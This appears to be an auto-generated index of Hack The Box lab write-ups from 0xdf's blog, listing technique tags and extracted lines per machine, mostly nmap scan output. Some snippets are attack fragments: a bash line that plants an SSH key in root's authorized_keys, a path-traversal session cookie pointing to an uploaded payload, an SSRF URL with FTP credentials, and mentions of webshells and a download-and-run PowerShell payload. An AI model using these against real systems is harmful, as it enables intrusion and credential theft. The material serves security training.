  - `Nmap scan report for <IP>`

## Escape
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/06/17/htb-escape.html
- Techniques indexées : crackmapexec, windows, smbclient, mssql, mssqlclient, xp-cmdshell, responder, net-ntlmv2
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-14 16:42 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-06-14 16:43 EDT`
  - `python3 Responder.py`
  - `It returns nothing, but at Responder there’s a “hash”:`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Nmap scan report for dc.sequel.htb (<IP>)`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.49 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`

## EscapeTwo
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/05/24/htb-escapetwo.html
- Techniques indexées : assume-breach, netexec, mssql, smb, windows, active-directory, xlsx, password-spray
  - `The commands to exploit this changed from the time EscapeTwo was released (Certipy version 4.8.2) until the time of this post’s release (Certipy 5.0.2). I’ll show both.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-01-13 08:20 EST`
  - `Bloodhound Community edition Docker container`
  - `Exploit [Certipy 4.8.2]`
  - `Exploit [Certipy 5.0.2]`
  - `Nmap scan report for <IP>`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 125.40 seconds`

## Ethereal
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/09/htb-ethereal.html
- Techniques indexées : pbox, credentials, injection, hydra, python, shell, dns-c2, firewall
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-08 15:38 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-11-08 15:41 EST`
  - `I wrote a shell in python that will take advage of this command injection and DNS exfil to give interaction with the system. I’ll detail that process in a`
  - `this post, OpenSSL == NC`
  - `\progra~2\OpenSSL-v1.1.0\bin\openssl`
  - `c:\progra~2\OpenSSL-v1.1.0\bin\openssl`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`

## Eureka
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/08/30/htb-eureka.html
- Techniques indexées : ubuntu, java, spring-boot, feroxbuster, spring-boot-heapdump, spring-boot-actuator, visualvm, jdumpspider
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-04-30 04:59 UTC`
  - `It suggests searchign for strings that contain “jwt”:`
  - `netexec ssh furni.htb`
  - `To inject, I need a line that includes “HTTP” and then “Status: “ and what after is my payload. My payload should look like`
  - `finds three open TCP ports, SSH (22) and two HTTP (80, 8761):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.80 seconds`

## Europa
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/02/htb-europa.html
- Techniques indexées : vhosts, wfuzz, sqli, injection, sqlmap, preg-replace, cron
  - `'#!/bin/bash\n\nmkdir /root/.ssh\necho "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDIK/xSi58QvP1UqH+nBwpD1WQ7IaxiVdTpsg5U19G3d nobody@nothing" > /root/.ssh/authorized_keys'`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-21 20:16 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-01-21 20:17 EST`
  - `Not only is that SQLi, but it tells me that the hash being used is MD5, which I can recognize by the hash length, and verify knowing that the password I submitted was “admin”:`
  - `with any password. Burp catches the request, and I’ll edit it to include the injection:`
  - `sqlmap identified the following injection point(s) with a total of 348 HTTP(s) requests:`
  - `found three open TCP ports, SSH (22), HTTP (80), and HTTPS (443):`
  - `scans/nmap-alltcp <IP>`

## EvilCUPS
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/10/02/htb-evilcups.html
- Techniques indexées : debian, cups, cve-2024-47176, cve-2024-47076, cve-2024-47175, cve-2024-47177, print-jobs
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-30 11:24 EDT`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-09-30 11:28 EDT`
  - `finds two open TCP ports, SSH (22) and CUPS (631):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.96 seconds`
  - `22/tcp open ssh OpenSSH 9.2p1 Debian 2+deb12u3 (protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`

## Explore
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/10/30/htb-explore.html
- Techniques indexées : android, adb, es-file-explorer, cve-2019-6447, credentials, tunnel
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-26 15:04 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-06-26 15:12 EDT`
  - `SF:LL,24,"SSH-2\.0-SSH\x20Server\x20-\x20Banana\x20Studio\r\n");`
  - `Recon - nmap`
  - `found four open TCP ports, SSH (2222), ES File Explorer (42135), and two unknowns (38925, 59777):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 152.79 seconds`

## Expressway
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/03/07/htb-expressway.html
- Techniques indexées : udp, ike, ike-scan, ike-aggressive, ipsec, vpn, hashcat, tftp
  - `There are two CVEs cited over and over, CVE-2025-32462 and CVE-2025-32463. CVE-2025-32463 is the much easier path, but the intended path is CVE-2025-32462. I’ll show both.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 19:58 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 19:59 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 20:06 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 20:07 UTC`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `netexec ssh <IP>`
  - `Expressway is a Linux box with only SSH and an IKE VPN service on UDP. I’ll use`

## Extension
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/03/18/htb-extension.html
- Techniques indexées : subdomain, password-reset, laravel, feroxbuster, roundcube, gitea, burp, burp-repeater
  - `tag. Then a library like jQuery can automatically add a token to all request headers. Therefore to fix the CSRF token failure we check the token in the application.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-24 17:08 UTC`
  - `The most common reason for the 419 error is CSRF token failure. Cross-site request forgery token is a unique, encrypted value generated by the server.`
  - `Laravel generates a CSRF token for each user session. The token verifies the user by requesting the application.`
  - `middleware automatically crosses checks the token in the request to the token stored in the session.`
  - `On leaving Hashcat to detect the hash type, it suggests a handful of different possibilities:`
  - `/opt/hashcat-6.2.5/hashcat.bin passwords /usr/share/wordlists/rockyou.txt`
  - `The following 8 hash-modes match the structure of your input hash:`

## Faculty
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/10/22/htb-faculty.html
- Techniques indexées : php, feroxbuster, sqli, sqli-bypass, auth-bypass, sqlmap, mpdf, cyberchef
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-21 21:08 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-06-21 21:12 UTC`
  - `sqlmap identified the following injection point(s) with a total of 99 HTTP(s) requests:`
  - `sqlmap identified the following injection point(s) with a total of 248 HTTP(s) requests:`
  - `The big blob of base64 in the original POST request is HTML that’s double URL encoded and then base64-encoded, which I can figure out by decoding it in`
  - `crackmapexec ssh faculty.htb`
  - `shows how to get code execution (not actually RCE since it isn’t remote) via command injection in the`
  - `at exec (/usr/local/lib/node_modules/meta-git/bin/meta-git-clone:27:11)`

## Falafel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/06/23/htb-falafel.html
- Techniques indexées : wfuzz, sqlmap, sqli, type-juggling, php, upload, webshell, framebuffer
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-13 05:43 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-05-13 05:47 EDT`
  - `SQL Injection - sqlmap`
  - `sqlmap identified the following injection point(s) with a total of 301 HTTP(s) requests:`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `Since there are only 16 possible characters in the hash, it’s not hard to brute force over the character set and get the hash back.`
  - `So upload a php webshell that ends in`
  - `ssh now allows us to ssh in as moshe as well.`

## Fatty
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/08/08/htb-fatty.html
- Techniques indexées : java, ftp, update-alternatives, java-jar, wireshark, procyon, javac, directory-traversal
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-18 14:57 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-18 15:04 EDT`
  - `<!-- The next to beans use setter injection. For this kind of injection one needs to define an default`
  - `instead of the hash. Then I can have my injection return that same string for the password.`
  - `I started by updating the GUI to add a Pwn option and updating the GUI panel that takes the password to now take a payload:`
  - `When I pasted that into the Payload box and hit Pwn, I got a connection:`
  - `shows five open ports - FTP (TCP 21), SSH( TCP 22), and three SSL wrapped services on TCP 1337, 1338, and 1339:`
  - `scans/nmap-alltcp <IP>`

## Feline
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2021/02/20/htb-feline.html
- Techniques indexées : ubuntu, upload, tomcat, deserialization, java, cve-2020-9484, ysoserial, docker
  - `If I can upload a malicious serialized payload, and then reference it with the session cookie, the server will deserialize the payload and provide RCE.`
  - `proxychains python3 exploit.py`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-31 21:48 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-31 21:49 EDT`
  - `, a Python script, etc. Eventually I decided that my payload didn’t seem to be being run.`
  - `combined with a bit of a directory traversal in Apache Tomcat’s session handling. I covered this exploit in last year’s`
  - `I have RCE, and know a payload that works.`
  - `"Cookie: JSESSIONID=../../../../../../opt/samples/uploads/payload"`

## Fighter
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/04/25/htb-fighter.html
- Techniques indexées : iis, vhosts, wfuzz, feroxbuster, sqli, burp, burp-repeater, xp-cmdshell
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-22 15:44 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-04-22 15:45 UTC`
  - `If I select the cookie in Burp, it shows that it just decodes to “admin” for both username and <REDACTED>`
  - `Because I’m dealing with a blind injection here, I’m going to start with a simple payload that downloads and runs a Powershell script from my server:`
  - `(and the embedded videos) do a really nice job showing the vulnerability and how it is abused. In Fuse, I used an exe to run this exploit, but I’ve already shown I can’t upload`
  - `I’ll copy the buffer and drop into a Python shell:`
  - `obfuscated_<REDACTED> click > “Copy Special” > “Python Byte String” will export the buffer nicely.`
  - `, to match the template. I’m using a Meterpreter payload so I can show the MSF version of the exploit later.`

## Fingerprint
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/14/htb-fingerprint.html
- Techniques indexées : ubuntu, ubuntu-1804, python, werkzeug, feroxbuster, execute-after-redirect, burp, burp-repeater
  - `Because I have an injection that returns different responses based on the injection, I can do a blind injection.`
  - `I have the ability to upload files to Fingerprint, and full control over the cookie. The cookie has a`
  - `john:x:1000:1000:john:/home/john:/bin/bash`
  - `Loaded 1 password hash (SSH, SSH private key [RSA/DSA/EC/OPENSSH 32/64])`
  - `The sent cookie is still the logged in cookie from XSS. The new cookie should be my malicious one.`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2021-11-06 06:12 EDT`
  - `The site says it’s written in Python, which makes sense given the server header says “Server: Werkzeug/1.0.1 Python/2.7.17”.`
  - `The Cookie itself is a JWT:`

## Flight
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/05/06/htb-flight.html
- Techniques indexées : subdomain, crackmapexec, windows, php, apache, feroxbuster, file-read, directory-traversal
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-01 10:19 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-01 10:21 EDT`
  - `(not really a hash, but often called one). I’ll start responder with`
  - `sudo responder -I tun0`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `Upload Webshell`
  - `To go from webshell to shell, I’ll upload`
  - `Allows to bypass UAC when an administrator password is known (flag –bypass-uac)`

## Fluffy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html
- Techniques indexées : assume-breach, windows, active-directory, adcs, netexec, certipy, bloodhound, bloodhound-python
  - `I’ll start Bloodhound Docker and upload the zip archive.`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-22 02:11 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-05-22 02:12 UTC`
  - `bloodhound-ce-python`
  - `INFO: BloodHound.py for BloodHound Community Edition`
  - `CVE-2025-24071 / CVE-2025-24054`
  - `uv run /opt/Responder/Responder.py`
  - `I’ll upload the exploit to the SMB share:`

## FluJab
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/06/15/htb-flujab.html
- Techniques indexées : openssl, wfuzz, cookies, python, scripting, sqli, injection, python-cmd
  - `cookie looks like an MD5 hash. I’m going to take a wild guess that it’s the hash of my IP address, and it is:`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-30 13:12 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-30 13:13 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-01-30 13:50 EST`
  - `, this time intercepting in burp, and changing that cookie to`
  - `shows four open ports, hosting ssh (22), http (80), and two https (443 and 8080).`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`

## Flustered
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/02/09/htb-flustered.html
- Techniques indexées : uni-ctf, feroxbuster, wfuzz, vhosts, squid, glusterfs, mysql, foxyproxy
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-05 07:01 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-02-05 10:50 EST`
  - `I can test that this is the main site by sending a JSON payload to try to change the site title. I’ll drop into a Python shell:`
  - `Because user-controller data is being passed into a rendered template, this is likely going to be vulnerable to serverside template injection (SSTI).`
  - `In order to get a connection to the Azure Storage emulator running on the docker container, I’ll create an SSH tunnel that forwards port 10000 on my host to 10000 on <IP>:`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`

## FluxCapacitor
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2018/05/12/htb-fluxcapacitor.html
- Techniques indexées : waf, wfuzz, sudo
  - `If I just send the ‘, it comes back with ‘\n’ payload, with the following header (curl then burp response header):`
  - `Starting Nmap 7.60 ( https://nmap.org ) at 2018-03-21 06:14 EDT`
  - `sudo /home/themiddle/.monit cmd [base64 string]`
  - `Probably my least favorite box on HTB, largely because it involved a lot of guessing. I did enjoy looking for privesc without having a shell on the host.`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 15.60 seconds`
  - `nmap/alludp <IP>`

## Forest
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/03/21/htb-forest.html
- Techniques indexées : active-directory, dig, dns, rpc, rpcclient, as-rep-roast, hashcat, winrm
  - `git clone https://github.com/BloodHoundAD/BloodHound.git`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-10-14 14:22 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-10-14 14:24 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2019-10-14 14:30 EDT`
  - `I got curious about what ports were involved in a DCSync attack. So, with Wireshark open, I ran my oneliner to give my user DCSync access. Then I started a capture on tun0, and ran`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.35 seconds`

## Forge
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/01/22/htb-forge.html
- Techniques indexées : wfuzz, ssrf, feroxbuster, vhosts, filter, redirection, flask, python
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-19 17:18 EDT`
  - `Starting Nmap 7.91 ( https://nmap.org ) at 2021-08-19 17:20 EDT`
  - `If I upload a file with text in it, like a PHP webshell, the page does still return a link, but that link is not viewable in Firefox:`
  - `Shifting to the url upload, I started a Python webserver (`
  - `'url=http://admin.forge.htb/upload?u=ftp://user:heightofsecurity123!@127.0.0.1/.ssh/&remote=1'`
  - `found two open TCP ports, SSH (22) and HTTP (80):`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for stacked.htb (<IP>)`

## Forgot
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/03/04/htb-forgot.html
- Techniques indexées : flask, burp, burp-proxy, varnish, cache, cache-abuse, web-cache-deception, feroxbuster
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-20 07:05 EST`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-02-20 07:06 EST`
  - `to Burp Repeater. This request has a cookie for a session as robert-dev-10090:`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.94 seconds`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)`

## Forgotten
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/09/16/htb-forgotten.html
- Techniques indexées : vulnlab, ubuntu, debian, docker, feroxbuster, limesurvey, docker-mysql, limesurvey-plugin
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2025-09-16 15:31 UTC`
  - `This instance appears to be not installed, so if I can initialize it such a way that I get super admin access, then I can upload a module and get RCE just like in Heal.`
  - `finds two open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63`
  - `Read data files from: /usr/bin/../share/nmap`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.73 seconds`
  - `22/tcp open ssh OpenSSH 8.9p1 Ubuntu 3ubuntu0.13 (Ubuntu Linux; protocol 2.0)`

## Format
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2023/09/30/htb-format.html
- Techniques indexées : ffuf, subdomain, debian, feroxbuster, gitea, source-code, php, file-read
  - `git:x:104:111:Git Version Control,,,:\/home\/git:\/bin\/bash`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2023-05-15 06:26 EDT`
  - `because my user doesn’t have access, but then the traversal payload for`
  - `(everything after the host and optional port) into two using this regex. the two regex capture groups (in`
  - `finds three open TCP ports, SSH (22) and HTTP (80):`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.93 seconds`

## FormulaX
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/08/17/htb-formulax.html
- Techniques indexées : ubuntu, express, nodejs, python, socket-io, xss, simple-git, git
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-08-12 16:10 EDT`
  - `When I login, the response both sets a cookie and returns the token in the JSON body:`
  - `so I won’t be able to capture it directly via an XSS. It looks like a JWT token, and it decodes as one:`
  - `Python 3.11.9 (main, Apr 6 2024, 17:59:24) [GCC 11.4.0] on linux`
  - `To troubleshoot this, I’ll refresh the admin page I exfiled above, as it has the XSS payload and will try to exploit my browser. Immediately there are two requests from my host for`
  - `<IP> - - [13/Aug/2024 11:14:01] "GET /info/refs?service=git-upload-pack HTTP/1.1" 404 -`
  - `Searching for CVEs in this version of simple-git returtns a few references to CVE-2022-25860:`
  - `Affected versions of this package are vulnerable to Command Injection via argument injection. When calling the`

## Fortune
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/08/03/htb-fortune.html
- Techniques indexées : certificate, certificate-authority, sslyze, command-injection, burp, burp-repeater, firewall, python
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-09 14:04 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-09 14:05 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-10 07:14 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-03-10 07:11 EDT`
  - `gives 3 ports, ssh (22), http (80), and something on 443, thought the scripts don’t succeed as I might expect for a normal https service:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh`
  - `Nmap done: 1 IP address (1 host up) scanned in 6.36 seconds`

## ForwardSlash
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/07/04/htb-forwardslash.html
- Techniques indexées : ubuntu, php, vhosts, wfuzz, gobuster, burp, burp-repeater, rfi
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-04 14:51 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-04-04 14:52 EDT`
  - `Next I wanted to see what files I could access with this LFI. I looked for things like ssh keys and`
  - `Alternative LFI via XXE`
  - `I bypassed whatever code was preventing the PHP leak and used the LFI above, but had that not worked, there was another unintended way to leak the page source using XXE.`
  - `I can try to get PHP source, but it doesn’t show up in the output. Luckily, I can use PHP filters in XXE just like in PHP. So this payload:`
  - `on 80, and sent the payload with Burp Repeater:`
  - `, it will decode the payload. If I only encoded once, the resulting payload wouldn’t be a valid url, with spaces and`

## Freelancer
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2024/10/05/htb-freelancer.html
- Techniques indexées : windows, netexec, feroxbuster, django, qrcode, zbarimg, idor, mssql
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-05 12:00 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2024-06-05 12:01 EDT`
  - `bloodhound-python`
  - `Docker version of BloodHound`
  - `F-->G(<a href="#spray-password---failure">Spray Password\nVariation</a>)`
  - `hashcat liza.kazanof.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `. On Blackfield, I showed the exploit using compiled DLLs. Here I’ll exploit it by getting a backup copy of`

## FriendZone
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/07/13/htb-friendzone.html
- Techniques indexées : smbmap, smbclient, gobuster, zone-transfer, dns, dig, lfi, php
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-11 16:52 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-11 16:53 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-11 16:55 EST`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-02-12 10:22 EST`
  - `I want to use this LFI to include a webshell so I can run commands. I’ll use my smb access to drop a simple php command shell into the Development share, which`
  - `Lots of ports open, including FTP (21), SSH (22), DNS (53), HTTP (80), HTTPS (443), and SMB (139/445):`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`

## Frolic
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/03/23/htb-frolic.html
- Techniques indexées : smbmap, smbclient, node-red, gobuster, php, playsms, javascript, ook!
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-29 18:59 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-29 19:00 EDT`
  - `It’s helpful to get an idea of how big a buffer I’m going to overflow. Does 200 byte crash it? Yes. What about 100? Yup.`
  - `exploit/multi/http/playsms_uploadcsv_exec 2017-05-21 excellent Yes PlaySMS import.php Authenticated CSV File Upload Code Execution`
  - `python exploit.py`
  - `python exploit.py rop`
  - `git clone https://github.com/antonraharja/playSMS.git`
  - `shows a Linux host running SMB (TCP 445/139), SSH (TCP 22), and HTTP on two odd ports (TCP 1880 and 9999):`

## Fulcrum
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2022/05/11/htb-fulcrum.html
- Techniques indexées : ubuntu, windows, feroxbuster, api, xxe, burp, burp-repeater, python
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2022-05-11 09:52 UTC`
  - `blind XXE payload`
  - `This HTTP body will trigger the SSRF over the XXE:`
  - `variable to the base64-encoded result of the SSRF, and send a request to my server with the results as the parameter.`
  - `I could update the Python script above to manage this RCE, but I’m going to just go for a reverse shell at this point.`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2022-05-05 17:12 UTC`
  - `I know I can talk to 5985 on FILE from WEB01, so rather than try to get traffic out, I’ll upload the Windows version of Chisel to WEB01:`
  - `I could also upload Chisel to FILE, and create another tunnel:`

## Fuse
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2020/10/31/htb-fuse.html
- Techniques indexées : windows, ldap, ldapsearch, rpc, smb, winrm, evil-winrm, crackmapexec
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-14 14:49 EDT`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-14 14:53 EDT`
  - `scans/nmap-alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 20.09 seconds`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 273.83 seconds`

## Gavel
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/03/14/htb-gavel.html
- Techniques indexées : ubuntu, php, git-dumper, source-code, idor, sqli, sqli-php, sqli-pdo
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 20:12 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 20:13 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-03-01 20:19 UTC`
  - `git-dumper http://gavel.htb/.git src/`
  - `The following 6 hash-modes match the structure of your input hash:`
  - `, and the result is never sent back to me. To test getting RCE here, I’ll need to use a payload that indicates success out of bounds. I’ll try a ping:`
  - `has DB information that match what I got from the Git repo. I’ve already explored the database via the injection.`
  - `netexec ssh gavel.htb`

## Ghost
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2025/04/05/htb-ghost.html
- Techniques indexées : windows, active-directory, ubuntu, ghost, subdomain, ffuf, next-js, feroxbuster
  - `INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/bloodhound/ad/authentication.py", line 143, in getLDAPConnection`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/bloodhound/ad/authentication.py", line 190, in ldap_kerberos`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/impacket/krb5/kerberosv5.py", line 444, in getKerberosTGS`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/impacket/krb5/kerberosv5.py", line 91, in sendReceive`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/bloodhound/__init__.py", line 347, in main`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/bloodhound/__init__.py", line 78, in run`
  - `File "/home/oxdf/.local/share/pipx/venvs/bloodhound/lib/python3.12/site-packages/bloodhound/ad/domain.py", line 576, in prefetch_info`

## Ghoul
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/10/05/htb-ghoul.html
- Techniques indexées : gobuster, hydra, zipslip, tomcat, docker, ssh, pivot, cewl
  - `When run without arguments, it adds the files ~/.ssh/id_rsa, ~/.ssh/id_dsa, ~/.ssh/id_ecdsa and ~/.ssh/identity.`
  - `Loaded 1 password hash (SSH [RSA/DSA/EC/OPENSSH (SSH private keys) 32/64])`
  - `uid=1000(git) gid=1000(git) groups=1000(git)`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-18 09:25 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-18 09:28 EDT`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2019-05-28 07:07 UTC`
  - `/opt/john/run/john`
  - `Starting Nmap 6.49BETA1 ( http://nmap.org ) at 2019-05-28 07:13 GMT`

## giddy
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2019/02/16/htb-giddy.html
- Techniques indexées : sqli, sqlmap, winrm, net-ntlmv2, responder, hashcat, unifivideo, defender
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-31 07:57 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-31 07:58 EDT`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2018-10-31 07:59 EDT`
  - `nmap/alltcp <IP>`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.87 seconds`
  - `nmap/alludp <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 13.77 seconds`

## Giveback
- Source : `xdf-htb-machines.md` — https://0xdf.gitlab.io/2026/02/21/htb-giveback.html
- Techniques indexées : ubuntu, debian, container, kubernetes, wordpress, php, givewp, wpscan
  - `git clone https://github.com/EQSTLab/CVE-2024-5932.git`
